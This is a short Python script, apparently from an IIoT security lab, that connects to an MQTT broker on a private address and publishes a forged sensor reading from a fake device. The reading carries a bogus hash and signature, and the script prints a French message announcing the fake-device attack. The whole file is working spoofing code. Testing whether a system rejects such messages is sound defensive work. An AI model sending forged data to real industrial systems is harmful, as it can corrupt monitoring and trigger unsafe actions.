import paho.mqtt.client as mqtt
import json, time

client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
client.connect("192.168.100.82", 1883)

message = {
    "device_id" : "ESP32_FAKE_HACKER",
    "temp"      : 99.9,
    "humidity"  : 0,
    "timestamp" : int(time.time()),
    "hash"      : "faux_hash_1234",
    "signature" : "fausse_signature"
}

client.publish("iiot/sensors/data", json.dumps(message))
print("Attaque Fake Device envoyée !")
client.disconnect()
